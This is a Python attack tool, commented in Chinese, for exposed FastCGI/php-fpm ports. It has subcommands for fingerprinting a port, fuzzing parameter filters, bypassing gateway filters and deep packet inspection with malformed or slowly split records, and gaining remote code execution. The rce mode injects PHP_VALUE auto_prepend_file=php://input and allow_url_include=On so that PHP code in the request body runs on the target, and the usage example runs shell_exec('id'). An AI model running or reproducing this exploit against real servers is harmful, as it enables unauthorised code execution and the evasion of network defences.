#!/usr/bin/env python3
"""fastcgi —— FastCGI/php-fpm 直连攻击套件(实战教训工具化)。

定位:端口扫出 9000 等非 Web 端口、直连是 php-fpm 时,禁止从零手搓协议
客户端。实战战例:php-fpm 直连面上「任何带名字的 FCGI_PARAMS → RST、
空参数 → 固定 canned 响应」,逐条结论都是手搓 30+ 发试出来的;且
「分段慢发 → 0B 干净关闭」曾被误判为失败,事后才意识到**可能是请求成功
而响应被链路设备吃掉**。本工具把画像/绕过/RCE/归因固化。

子命令:
  baseline <host:port>      空参数基线(判活 + canned 响应指纹)
  fuzz      <host:port>     参数名矩阵 + record type 1..255 + 结构变体,
                            输出「哪些名放行/哪些 type 放行」= 网关策略画像
  bypass    <host:port>     绕过语料:终结符先行+后置参数 / 4字节长编码 /
                            keep-alive 二请求 / 分段慢发 / 参数前置于 BEGIN /
                            空名携带 value / padding 藏 payload
  rce       <host:port> --script <绝对路径.php> --code '<?php ...'
            PHP_VALUE=auto_prepend_file=php://input + PHP_ADMIN_VALUE=
            allow_url_include=On + body=代码;--split/--delay 分段发送
  attr      <host:port> [--port2 X]  RST 归因矩阵:目标策略 vs 链路 DPI 行为学判据

判定语汇(与 diffuzz 一致):
  RST            = 连接被重置(常伴未读数据,策略拒绝)
  0B干净关闭     = 请求被"处理"但无响应 → **可能是响应被链路吃掉,
                   用 --split/--delay 换分段重试,勿直接判死**
  canned        = 网关注入自己的参数跑了默认脚本(X-Powered-By+空体)

用法:
  python3 fastcgi.py baseline 10.0.0.1:9000
  python3 fastcgi.py fuzz 10.0.0.1:9000
  python3 fastcgi.py rce 10.0.0.1:9000 --script /var/www/html/index.php \
      --code '<?php echo "PWN:".shell_exec("id"); ?>' --split 8 --delay 0.05
"""
import argparse
import socket
import struct
import sys
import threading
import time

FCGI_BEGIN, FCGI_ABORT, FCGI_END = 1, 2, 3
FCGI_PARAMS, FCGI_STDIN, FCGI_STDOUT, FCGI_STDERR = 4, 5, 6, 7
FCGI_DATA, FCGI_GET_VALUES, FCGI_GET_VALUES_RESULT = 8, 9, 10

PARAM_NAMES = [
    "SCRIPT_FILENAME", "SCRIPT_NAME", "DOCUMENT_ROOT", "REQUEST_METHOD",
    "CONTENT_TYPE", "CONTENT_LENGTH", "QUERY_STRING", "REQUEST_URI",
    "DOCUMENT_URI", "SERVER_PROTOCOL", "SERVER_NAME", "SERVER_PORT",
    "SERVER_SOFTWARE", "REMOTE_ADDR", "REMOTE_PORT", "GATEWAY_INTERFACE",
    "GATEWAY_PROTOCOL", "REDIRECT_STATUS", "PATH_INFO", "PATH_TRANSLATED",
    "HTTP_HOST", "HTTP_COOKIE", "HTTP_AUTHORIZATION", "REQUEST_SCHEME",
    "HTTPS", "FCGI_ROLE", "PHP_VALUE", "PHP_ADMIN_VALUE",
    "FUNCTION", "HANDLER", "CODE", "RUNTIME", "EVENT", "INVOCATION",
]

RCE_PARAMS_ORDER = [
    ("GATEWAY_PROTOCOL", "FastCGI/1.0"),
    ("REQUEST_METHOD", "POST"),
    ("SCRIPT_FILENAME", ""),          # --script
    ("SCRIPT_NAME", "/index.php"),
    ("SERVER_SOFTWARE", "fastcgi.py"),
    ("REMOTE_ADDR", "127.0.0.1"),
    ("SERVER_NAME", "localhost"),
    ("SERVER_PROTOCOL", "HTTP/1.1"),
    ("CONTENT_TYPE", "application/x-www-form-urlencoded"),
    ("CONTENT_LENGTH", ""),           # len(body)
    ("PHP_VALUE", "auto_prepend_file=php://input"),
    ("PHP_ADMIN_VALUE", "allow_url_include=On"),
]


def rec(rtype: int, content: bytes, rid: int = 1) -> bytes:
    n = len(content)
    pad = (8 - n % 8) % 8
    return (struct.pack(">BBHHBB", 1, rtype, rid, n, pad, 0)
            + content + b"\x00" * pad)


def pair(name: bytes, value: bytes, four_byte_len: bool = False) -> bytes:
    def L(b: bytes) -> bytes:
        if not four_byte_len and len(b) < 128:
            return bytes([len(b)])
        return struct.pack(">I", len(b) | 0x80000000)
    return L(name) + name + L(value) + value


def begin(flags: int = 0, rid: int = 1, role: int = 1) -> bytes:
    return rec(FCGI_BEGIN, struct.pack(">HBxxxxx", role, flags), rid)


def parse_records(data: bytes) -> list[tuple[int, int, bytes]]:
    out, i = [], 0
    while i + 8 <= len(data):
        _, typ, rid, n, pad, _ = struct.unpack(">BBHHBB", data[i:i + 8])
        if len(data) < i + 8 + n + pad:
            out.append((typ, rid, data[i + 8:]))  # 尾部残缺
            break
        out.append((typ, rid, data[i + 8:i + 8 + n]))
        i += 8 + n + pad
    return out


def classify(host: str, port: int, payload: bytes, timeout: float = 5,
             split: int = 0, delay: float = 0.0) -> dict:
    """发一整段 FastCGI 请求流,返回 {outcome, n, stdout, records}。"""
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
    except Exception as e:
        return {"outcome": f"CONN_ERR:{type(e).__name__}", "n": 0,
                "stdout": b"", "records": []}
    try:
        if split and delay:
            for i in range(0, len(payload), split):
                s.sendall(payload[i:i + split])
                time.sleep(delay)
        else:
            s.sendall(payload)
        data = b""
        try:
            while True:
                x = s.recv(65536)
                if not x:
                    break
                data += x
                if len(data) > 1048576:
                    break
        except ConnectionResetError:
            return {"outcome": "RST", "n": len(data), "stdout": b"",
                    "records": parse_records(data)}
        except socket.timeout:
            return {"outcome": "TIMEOUT", "n": len(data), "stdout": b"",
                    "records": parse_records(data)}
        recs = parse_records(data)
        stdout = b"".join(p for t, _, p in recs if t == FCGI_STDOUT)
        return {"outcome": ("CLOSE0" if not data else "RESP"),
                "n": len(data), "stdout": stdout, "records": recs}
    finally:
        try:
            s.close()
        except Exception:
            pass


def fmt_result(r: dict) -> str:
    if r["outcome"] == "RST":
        return "RST(策略拒绝?)"
    if r["outcome"] == "CLOSE0":
        return "0B干净关闭(**可能是响应被链路吃掉,--split/--delay 重试!**)"
    if r["outcome"].startswith("CONN_ERR"):
        return r["outcome"]
    hdr = r["stdout"].split(b"\r\n\r\n", 1)
    body = hdr[1] if len(hdr) == 2 else r["stdout"]
    return f"resp {r['n']}B body={body[:60]!r}"


# ---------------- 子命令 ----------------

def cmd_baseline(a) -> int:
    req = begin() + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b"")
    r = classify(a.host, a.port, req, a.timeout)
    print(f"[baseline 空参数] {fmt_result(r)}")
    for t, rid, p in r["records"]:
        print(f"    type={t} rid={rid} len={len(p)}: {p[:70]!r}")
    if r["stdout"].startswith(b"X-Powered-By"):
        print("  → X-Powered-By 头 + 空体 = php-fpm 活着(canned/默认脚本);"
              "继续 fuzz 画像参数策略")
    return 0


def cmd_fuzz(a) -> int:
    base = begin()
    results = {}
    for name in PARAM_NAMES:
        req = base + rec(FCGI_PARAMS, pair(name.encode(), b"1")) \
              + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b"") + rec(FCGI_STDIN, b"")
        results[name] = classify(a.host, a.port, req, a.timeout)["outcome"]
    passed = [n for n, o in results.items() if o not in ("RST", "CLOSE0")]
    print(f"[参数名矩阵 {len(PARAM_NAMES)} 发] 放行: {passed or '无(全部 RST/0B)'}")
    if not passed:
        print("  → 参数名全拒 = 前置网关策略;走 bypass 语料 / attr 归因")
    import concurrent.futures as cf
    def type_probe(t):
        req = begin() + rec(t, b"\x01A\x011") + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b"")
        return t, classify(a.host, a.port, req, min(a.timeout, 3))["outcome"]
    types_alive = []
    with cf.ThreadPoolExecutor(16) as ex:
        for t, out in ex.map(type_probe, [t for t in range(1, 256) if t != FCGI_BEGIN]):
            if out not in ("RST", "CLOSE0"):
                types_alive.append(t)
    dead = [t for t in (FCGI_PARAMS,) if t not in types_alive]
    print(f"[record type 1..255] 全放行={len(types_alive)} 个;被拒 type:"
          f" {[t for t in range(1,256) if t not in types_alive and t != FCGI_BEGIN] or '无'}")
    if FCGI_PARAMS not in types_alive:
        print(f"  → 仅 type {FCGI_PARAMS}(带非空名)被拒 = FastCGI 参数过滤;"
              "终结符先行/后置参数是第一发绕过(bypass)")
    return 0


def cmd_bypass(a) -> int:
    real = pair(b"SCRIPT_FILENAME", b"/var/www/html/index.php")
    val = pair(b"PHP_VALUE", b"auto_prepend_file=php://input")
    cases = {
        "终结符先行+后置参数": begin() + rec(FCGI_PARAMS, b"")
        + rec(FCGI_PARAMS, real) + rec(FCGI_STDIN, b"X") + rec(FCGI_STDIN, b""),
        "4字节长编码": begin() + rec(FCGI_PARAMS, pair(b"SCRIPT_FILENAME",
        b"/var/www/html/index.php", four_byte_len=True)) + rec(FCGI_PARAMS, b"")
        + rec(FCGI_STDIN, b"") + rec(FCGI_STDIN, b""),
        "参数前置于BEGIN": rec(FCGI_PARAMS, real) + begin()
        + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b""),
        "空名携带value": begin() + rec(FCGI_PARAMS, b"\x00" + pair(b"", b"/x.php")[1:])
        + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b""),
        "padding藏payload": begin()[:7] + bytes([96]) + b"\x00" * 4 + real
        + b"\x00" * 88 + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b""),
    }
    # keep-alive 二请求
    def keepalive_case():
        r1 = classify(a.host, a.port,
                      begin(flags=1) + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b""),
                      a.timeout)
        return r1
    for name, req in cases.items():
        r = classify(a.host, a.port, req, a.timeout)
        print(f"[{name:24s}] {fmt_result(r)}")
    r1 = keepalive_case()
    print(f"[{'首请求keepalive':24s}] {fmt_result(r1)}")
    if r1["outcome"] == "RESP":
        print("  → 首请求通;同连接第二请求带参数试试 rce --keepalive 二段")
    # 分段慢发(对"响应被吃"场景)
    req = begin() + rec(FCGI_PARAMS, real) + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b"")
    r = classify(a.host, a.port, req, a.timeout, split=4, delay=0.05)
    print(f"[{'分段慢发(4B/50ms)':24s}] {fmt_result(r)}")
    print("  → 若直发 RST 而分段变 0B/RESP:链路 DPI 嫌疑大,响应可能被吃;"
          "把 payload 拆更细/更慢重试,并以 attr 定论")
    return 0


def cmd_rce(a) -> int:
    body = a.code.encode("utf-8", "replace")
    params = []
    for k, v in RCE_PARAMS_ORDER:
        if k == "SCRIPT_FILENAME":
            v = a.script
        if k == "CONTENT_LENGTH":
            v = str(len(body))
        params.append((k, v))
    pstream = b"".join(pair(k.encode(), v.encode()) for k, v in params)
    req = begin() + rec(FCGI_PARAMS, pstream) + rec(FCGI_PARAMS, b"")
    for i in range(0, len(body), 65535):
        req += rec(FCGI_STDIN, body[i:i + 65535])
    req += rec(FCGI_STDIN, b"")
    r = classify(a.host, a.port, req, a.timeout, split=a.split, delay=a.delay)
    print(f"[rce {'分帧' if a.split else '直发'}] {fmt_result(r)}")
    for t, rid, p in r["records"]:
        if t == FCGI_STDERR:
            print(f"    STDERR: {p[:120]!r}")
    hdr = r["stdout"].split(b"\r\n\r\n", 1)
    body_out = hdr[1] if len(hdr) == 2 else r["stdout"]
    print(f"    输出体: {body_out[:400]!r}")
    if b"PHP Warning" in body_out or b"failed to open stream" in body_out:
        print("  → auto_prepend 生效但 php://input 读失败:"
              "确认 PHP_ADMIN_VALUE=allow_url_include 已带、body 非空")
    if not body_out and r["outcome"] == "CLOSE0":
        print("  → 0B 干净关闭:换 --split 8 --delay 0.05 再试(响应可能被链路吃)")
    return 0


def cmd_attr(a) -> int:
    real = pair(b"SCRIPT_FILENAME", b"/var/www/html/index.php") \
        + pair(b"PHP_VALUE", b"auto_prepend_file=php://input")
    matrix = {
        "空参数(对照)": begin() + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b""),
        "带名参数直发": begin() + rec(FCGI_PARAMS, real) + rec(FCGI_PARAMS, b"")
        + rec(FCGI_STDIN, b""),
        "带名参数分段": None,  # 下面 split 发
        "终结符先行": begin() + rec(FCGI_PARAMS, b"") + rec(FCGI_PARAMS, real)
        + rec(FCGI_STDIN, b""),
    }
    print("[RST 归因矩阵]")
    out = {}
    for name, req in matrix.items():
        if req is None:
            r = classify(a.host, a.port, matrix["带名参数直发"], a.timeout,
                         split=4, delay=0.05)
        else:
            r = classify(a.host, a.port, req, a.timeout)
        out[name] = r["outcome"]
        print(f"  {name:16s} => {fmt_result(r)}")
    if a.port2:
        r = classify(a.host, a.port2, matrix["带名参数直发"], min(a.timeout, 4))
        out["同payload打port2"] = r["outcome"]
        print(f"  {'同payload打port2':16s} => {fmt_result(r)}")
    print("[判读]")
    if out.get("带名参数直发") == "RST" and out.get("带名参数分段") != "RST":
        print("  - 直发 RST、分段不 RST → 链路 DPI 嫌疑大(对包敏感):"
              "细分段+慢发推进,响应侧同样可能被吃,逐段确认")
    if out.get("带名参数直发") == "RST" and out.get("带名参数分段") == "RST" \
            and out.get("终结符先行") != "RST":
        print("  - 分段仍 RST、终结符先行放行 → 目标侧协议策略(参数过滤),"
              "打后置参数/keepalive 二请求等结构差异(bypass)")
    if out.get("空参数(对照)") not in ("RESP",):
        print("  - 空参数都不通:先确认端口真是 php-fpm(baseline/超时重试,"
              "容器瞬断 ~10s 恢复后再判)")
    print("  - TTL 无法从用户态 TCP 直接观测,以上为行为学判据;"
          "RST 出现在 send 后立即 vs recv 中,可再用手抓包佐证")
    return 0


# ---------------- selftest:本地迷你 FastCGI 假服务器 ----------------

class MiniFCGI:
    """模拟:①参数过滤网关(非空名 → SO_LINGER RST);②真 php-fpm
    (PHP_VALUE auto_prepend + body `<?php echo "MARK"...` → 回显 MARK)。"""

    def __init__(self, mode: str):
        self.mode = mode
        self.srv = socket.socket()
        self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.srv.bind(("127.0.0.1", 0))
        self.srv.listen(8)
        self.port = self.srv.getsockname()[1]
        threading.Thread(target=self._loop, daemon=True).start()

    def _loop(self):
        while True:
            try:
                c, _ = self.srv.accept()
            except OSError:
                return
            threading.Thread(target=self._handle, args=(c,), daemon=True).start()

    def _rst(self, c):
        c.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
        c.close()

    def _handle(self, c):
        try:
            c.settimeout(3)
            buf, params, body, begun, params_done = b"", {}, b"", False, False
            while True:
                d = c.recv(65536)
                if not d:
                    c.close()
                    return
                buf += d
                while len(buf) >= 8:
                    _, t, rid, n, pad, _ = struct.unpack(">BBHHBB", buf[:8])
                    if len(buf) < 8 + n + pad:
                        break
                    payload = buf[8:8 + n]
                    buf = buf[8 + n + pad:]
                    if t == FCGI_BEGIN:
                        begun = True
                    elif t == FCGI_PARAMS:
                        if n == 0 or params_done:
                            # 终结符后停止解析(实战网关行为:后置参数被忽略不 RST)
                            params_done = True
                            continue
                        i = 0
                        while i < len(payload):
                            l1 = payload[i]
                            if l1 & 0x80:
                                l1 = struct.unpack(">I", payload[i:i + 4])[0] & 0x7FFFFFFF
                                i += 4
                            else:
                                i += 1
                            name = payload[i:i + l1]
                            i += l1
                            l2 = payload[i] if i < len(payload) else 0
                            if l2 & 0x80:
                                l2 = struct.unpack(">I", payload[i:i + 4])[0] & 0x7FFFFFFF
                                i += 4
                            else:
                                i += 1
                            val = payload[i:i + l2]
                            i += l2
                            params[name] = val
                            if self.mode == "filter" and name:
                                self._rst(c)  # 非空名 → RST
                                return
                    elif t == FCGI_STDIN:
                        if n == 0:
                            # 请求完成 → 应答
                            pv = params.get(b"PHP_VALUE", b"")
                            pav = params.get(b"PHP_ADMIN_VALUE", b"")
                            out = b""
                            if b"auto_prepend_file=php://input" in pv \
                                    and b"allow_url_include=On" in pav and body:
                                m = __import__("re").search(
                                    rb'echo\s+"([^"]*)"', body)
                                out = (m.group(1) if m else b"") + b"\n"
                            elif not params:
                                out = b""
                            resp = (b"X-Powered-By: PHP/5.6.40\r\n"
                                    b"Content-type: text/html; charset=UTF-8\r\n\r\n" + out)
                            c.sendall(rec(FCGI_STDOUT, resp)
                                      + rec(FCGI_END, b"\x00" * 8))
                            if self.mode == "filter" and not params:
                                c.close()
                                return
                            # plain 模式保持连接
                            body, params, params_done = b"", {}, False
                        else:
                            body += payload
        except Exception:
            try:
                c.close()
            except Exception:
                pass


def selftest() -> int:
    # filter 模式:baseline 通、带名 RST、终结符先行不 RST、rce 被挡
    f = MiniFCGI("filter")
    r = classify("127.0.0.1", f.port,
                 begin() + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b""))
    assert r["outcome"] == "RESP" and r["stdout"].startswith(b"X-Powered-By"), r
    r = classify("127.0.0.1", f.port,
                 begin() + rec(FCGI_PARAMS, pair(b"SCRIPT_FILENAME", b"/x.php"))
                 + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, b""))
    assert r["outcome"] == "RST", r
    r = classify("127.0.0.1", f.port,
                 begin() + rec(FCGI_PARAMS, b"") + rec(FCGI_PARAMS,
                 pair(b"SCRIPT_FILENAME", b"/x.php")) + rec(FCGI_STDIN, b""))
    assert r["outcome"] != "RST", r  # 终结符先行不 RST(放行或 0B)
    # plain 模式:rce 全参数 → MARK 回显
    p = MiniFCGI("plain")
    body = b'<?php echo "PWNED-MARK"; ?>'
    ps = [(k, (v if k not in ("SCRIPT_FILENAME", "CONTENT_LENGTH")
               else ("/x.php" if k == "SCRIPT_FILENAME" else str(len(body)))))
          for k, v in RCE_PARAMS_ORDER]
    req = begin() + rec(FCGI_PARAMS, b"".join(pair(k.encode(), v.encode())
                                              for k, v in ps)) \
        + rec(FCGI_PARAMS, b"") + rec(FCGI_STDIN, body) + rec(FCGI_STDIN, b"")
    r = classify("127.0.0.1", p.port, req, 5)
    assert b"PWNED-MARK" in r["stdout"], r
    # 分段发送也通
    r2 = classify("127.0.0.1", p.port, req, 5, split=16, delay=0.01)
    assert b"PWNED-MARK" in r2["stdout"], r2
    print("fastcgi selftest: PASS(baseline/filters RST/终结符先行/rce 回显/分段)")
    return 0


def main() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="FastCGI/php-fpm 直连攻击套件")
    sub = ap.add_subparsers(dest="cmd", required=True)
    for name in ("baseline", "fuzz", "bypass", "attr"):
        sp = sub.add_parser(name)
        sp.add_argument("target", help="host:port")
        sp.add_argument("--timeout", type=float, default=5)
        if name == "attr":
            sp.add_argument("--port2", type=int, default=0,
                            help="第二端口对照(链路 DPI 归因)")
    rp = sub.add_parser("rce")
    rp.add_argument("target")
    rp.add_argument("--script", required=True, help="SCRIPT_FILENAME 绝对路径")
    rp.add_argument("--code", required=True, help="PHP 代码(将作 php://input)")
    rp.add_argument("--split", type=int, default=0)
    rp.add_argument("--delay", type=float, default=0.0)
    rp.add_argument("--timeout", type=float, default=8)
    a = ap.parse_args()
    a.host, _, a.port = a.target.partition(":")
    a.port = int(a.port or 9000)
    return {"baseline": cmd_baseline, "fuzz": cmd_fuzz, "bypass": cmd_bypass,
            "rce": cmd_rce, "attr": cmd_attr}[a.cmd](a)


if __name__ == "__main__":
    sys.exit(main())
